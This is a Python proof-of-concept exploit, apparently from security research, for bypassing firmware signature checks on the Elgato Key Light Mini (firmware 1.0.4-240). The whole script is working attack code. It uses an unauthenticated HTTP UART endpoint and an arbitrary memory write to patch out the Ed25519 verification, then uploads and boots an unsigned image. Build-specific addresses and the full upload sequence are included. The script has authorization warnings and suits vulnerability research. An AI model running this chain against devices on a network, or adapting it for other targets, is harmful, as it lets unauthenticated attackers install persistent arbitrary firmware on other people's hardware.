#!/usr/bin/env python3
"""Proof of concept for the Key Light Mini firmware signature bypass.

FOR AUTHORIZED TESTING ON HARDWARE YOU OWN.

The chain, all over HTTP and with no credentials:

  1. POST /elgato/uart runs Realtek AT commands.
  2. ATSE is an unchecked 32-bit write to any address.
  3. The Elgato application runs from writable PSRAM.
  4. One write redirects the Ed25519 check to a "return 0" gadget.
  5. The normal update path then accepts an unsigned image.
  6. execute moves the boot marker, and the unsigned image boots.

The Ed25519 signature is enforced by the application, not by the boot loader.
The boot loader picks a slot by the plain text "81958711". That is why step 6
works.

The three addresses below come from firmware 1.0.4-240 for board type 202.
They will be wrong for any other build. See ../07-unsigned-code.md for how to
find them again.
"""

from __future__ import annotations

import argparse
import json
import struct
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
import elgato_fw  # noqa: E402

PORT = 9123
CHUNK = 4096

# --- build-specific offsets: firmware 1.0.4-240, board type 202 -------------
TARGET_BUILD = 240
TARGET_BOARD = 202
VERIFY_PTR_SLOT = 0x0200ED94   # literal slot holding the Ed25519 entry pointer
RETURN_ZERO_GADGET = 0x0E001009  # "movs r0,#0 ; bx lr" (Thumb bit set)
BRIGHTNESS_GLOBAL = 0x10025C80   # brightness * 100, used only to prove a write


class PocError(Exception):
    pass


def req(host, method, path, body=None, ctype=None, timeout=90):
    r = urllib.request.Request(f"http://{host}:{PORT}{path}", data=body,
                               method=method)
    if ctype:
        r.add_header("Content-Type", ctype)
    try:
        with urllib.request.urlopen(r, timeout=timeout) as resp:
            return resp.status, resp.read()
    except urllib.error.HTTPError as e:
        return e.code, e.read()
    except Exception as e:                      # noqa: BLE001
        return None, str(e).encode()


def info(host, timeout=10):
    st, b = req(host, "GET", "/elgato/accessory-info", timeout=timeout)
    if st != 200:
        raise PocError(f"accessory-info returned {st}")
    return json.loads(b)


def uart(host, command: str):
    """Send one AT command. The device answers 200 whatever happens."""
    return req(host, "POST", "/elgato/uart", command.encode(), "text/plain")[0]


def atse(host, address: int, value: int):
    """Arbitrary 32-bit write. Both fields are hexadecimal, comma separated."""
    return uart(host, f"ATSE={address:08X},{value:08X}")


def settle(host, need=3, limit=180):
    t0, ok = time.time(), 0
    while time.time() - t0 < limit:
        st, _ = req(host, "GET", "/elgato/accessory-info", timeout=5)
        ok = ok + 1 if st == 200 else 0
        if ok >= need:
            return True
        time.sleep(2)
    return False


def check_build(host, force=False):
    d = info(host)
    if d.get("hardwareBoardType") != TARGET_BOARD or \
            d.get("firmwareBuildNumber") != TARGET_BUILD:
        msg = (f"device is board {d.get('hardwareBoardType')} build "
               f"{d.get('firmwareBuildNumber')}, but the offsets in this "
               f"script are for board {TARGET_BOARD} build {TARGET_BUILD}")
        if not force:
            raise PocError(msg + " (use --force to try anyway)")
        print(f"WARNING: {msg}")
    return d


# --- commands ---------------------------------------------------------------

def cmd_check(a):
    d = info(a.host)
    print(f"product   {d.get('productName')}")
    print(f"board     {d.get('hardwareBoardType')}")
    print(f"firmware  {d.get('firmwareVersion')}-{d.get('firmwareBuildNumber')}")
    post = uart(a.host, "?")
    get = req(a.host, "GET", "/elgato/uart", timeout=8)[0]
    print(f"POST /elgato/uart -> HTTP {post}   (200 means the endpoint is live)")
    print(f"GET  /elgato/uart -> HTTP {get}   (404 expected, POST only)")
    r = urllib.request.Request(f"http://{a.host}:{PORT}/elgato/accessory-info")
    r.add_header("Origin", "http://example.invalid")
    try:
        with urllib.request.urlopen(r, timeout=8) as resp:
            oc = resp.status
    except urllib.error.HTTPError as e:
        oc = e.code
    print(f"with an Origin header -> HTTP {oc}   (403 expected, blocks browsers)")
    return 0


def cmd_write_test(a):
    """Prove the arbitrary write without touching the update path."""
    check_build(a.host, a.force)
    before = json.loads(req(a.host, "GET", "/elgato/lights")[1])
    print(f"before: {before}")
    for pct in (25, 50):
        atse(a.host, BRIGHTNESS_GLOBAL, pct * 100)
        time.sleep(1)
        now = json.loads(req(a.host, "GET", "/elgato/lights")[1])
        got = now["lights"][0].get("brightness")
        print(f"wrote {pct*100} -> brightness reads {got}   "
              f"{'OK' if got == pct else 'MISMATCH'}")
    req(a.host, "PUT", "/elgato/lights", json.dumps(before).encode(),
        "application/json")
    print("restored the original light state")
    return 0


def cmd_patch_image(a):
    """Build an unsigned image by replacing a same-length string."""
    data = bytearray(Path(a.infile).read_bytes())
    old, new = a.old.encode(), a.new.encode()
    if len(old) != len(new):
        raise PocError("the replacement must be the same length as the original")
    pos = data.find(old + b"\x00")
    if pos < 0:
        raise PocError(f"{a.old!r} not found in the image")
    data[pos:pos + len(new)] = new

    hdr = elgato_fw.parse_header(bytes(data))
    payload_start = hdr.payload_offset
    ota = elgato_fw.parse_ota(bytes(data[payload_start:]))
    img_start = payload_start + ota["image_offset"]
    img = bytes(data[img_start:img_start + ota["image_size"]])
    new_sum = sum(img) & 0xFFFFFFFF
    struct.pack_into("<I", data, payload_start + 16, new_sum)

    Path(a.outfile).write_bytes(bytes(data))
    src = Path(a.infile).read_bytes()
    diffs = [i for i in range(len(src)) if src[i] != data[i]]
    print(f"wrote {a.outfile}")
    print(f"  string at file offset {pos}: {a.old!r} -> {a.new!r}")
    print(f"  checksum -> 0x{new_sum:08X}")
    print(f"  bytes changed: {len(diffs)} of {len(src)}")
    print(f"  signature is now invalid, checksum is consistent")
    return 0


def upload(host, data, label="upload"):
    st, b = req(host, "PUT", "/elgato/firmware-update/prepare",
                json.dumps({"size": len(data)}).encode(), "application/json")
    if st != 200:
        raise PocError(f"prepare failed: HTTP {st} {b[:80]!r}")
    off, t0, retried = 0, time.time(), 0
    while off < len(data):
        chunk = data[off:off + CHUNK]
        for attempt in range(4):
            st, b = req(host, "PUT",
                        f"/elgato/firmware-update/data?offset={off}",
                        chunk, "application/octet-stream")
            if st in (200, 202):
                break
            if st == 408 and attempt < 3:
                retried += 1
                time.sleep(0.3)
                continue
            break
        if st not in (200, 202):
            pct = off * 100.0 / len(data)
            raise PocError(f"{label} rejected at {off} ({pct:.1f}%): "
                           f"HTTP {st} {b[:90].decode(errors='replace')}")
        off += len(chunk)
        if off % (CHUNK * 32) == 0:
            print(f"\r  {off}/{len(data)} bytes", end="", flush=True)
    # 202 on the final chunk is success: the handler sets 202 before it tests
    # the signature and only changes it to 400 on a failure.
    print(f"\r  {off}/{len(data)} bytes accepted, final HTTP {st} "
          f"({time.time()-t0:.0f}s, {retried} retries)")
    return st


def cmd_install(a):
    d = check_build(a.host, a.force)
    data = Path(a.file).read_bytes()
    hdr = elgato_fw.parse_header(data)
    signed = elgato_fw.verify(data, hdr)
    print(f"device   {d.get('productName')} "
          f"{d.get('firmwareVersion')}-{d.get('firmwareBuildNumber')}")
    print(f"image    {hdr.full_version} for {hdr.board_name}, "
          f"signature {'VALID' if signed else 'INVALID'}")

    if not signed:
        if not a.i_understand:
            raise PocError("the image is unsigned; pass --i-understand to go on")
        print("\npatching the signature test in RAM")
        st = atse(a.host, VERIFY_PTR_SLOT, RETURN_ZERO_GADGET)
        print(f"  ATSE HTTP {st}")
        time.sleep(2)
        if not settle(a.host, need=1, limit=30):
            raise PocError("the light stopped answering after the write")

    print("uploading")
    upload(a.host, data)

    if not a.execute:
        print("\nUploaded but NOT executed. The boot marker did not move and "
              "the light still runs its old firmware.\nPass --execute to boot "
              "this image.")
        return 0

    print("\nCAUTION: sending execute. This is the irreversible step.")
    st, b = req(a.host, "POST", "/elgato/firmware-update/execute", timeout=60)
    print(f"  execute HTTP {st}")
    if st != 200:
        raise PocError(f"execute failed: {b[:90]!r}")
    print("waiting for the light")
    if not settle(a.host, limit=240):
        raise PocError("the light did not come back; it can need UART recovery")
    d = info(a.host)
    print(f"\nback up: {d.get('productName')!r} "
          f"{d.get('firmwareVersion')}-{d.get('firmwareBuildNumber')}")
    return 0


def main() -> int:
    ap = argparse.ArgumentParser(
        description=__doc__.splitlines()[0],
        formatter_class=argparse.RawDescriptionHelpFormatter,
        epilog="Use this only on a device you own.")
    ap.add_argument("--host", required=False)
    ap.add_argument("--force", action="store_true",
                    help="run even when the build does not match the offsets")
    sub = ap.add_subparsers(dest="cmd", required=True)

    p = sub.add_parser("check", help="read the device and test the endpoint")
    p.set_defaults(func=cmd_check)

    p = sub.add_parser("write-test",
                       help="prove the arbitrary write, then undo it")
    p.set_defaults(func=cmd_write_test)

    p = sub.add_parser("patch-image", help="build an unsigned image (offline)")
    p.add_argument("infile")
    p.add_argument("outfile")
    p.add_argument("--old", default="Elgato Key Light Mini")
    p.add_argument("--new", default="CUSTOM Key Light Mini")
    p.set_defaults(func=cmd_patch_image)

    p = sub.add_parser("install", help="install an image, signed or not")
    p.add_argument("file")
    p.add_argument("--execute", action="store_true",
                   help="move the boot marker and start the image")
    p.add_argument("--i-understand", action="store_true",
                   help="required for an unsigned image")
    p.set_defaults(func=cmd_install)

    args = ap.parse_args()
    if args.cmd != "patch-image" and not args.host:
        ap.error("--host is required for this command")
    try:
        return args.func(args)
    except (PocError, elgato_fw.FormatError) as exc:
        print(f"error: {exc}", file=sys.stderr)
        return 2


if __name__ == "__main__":
    raise SystemExit(main())
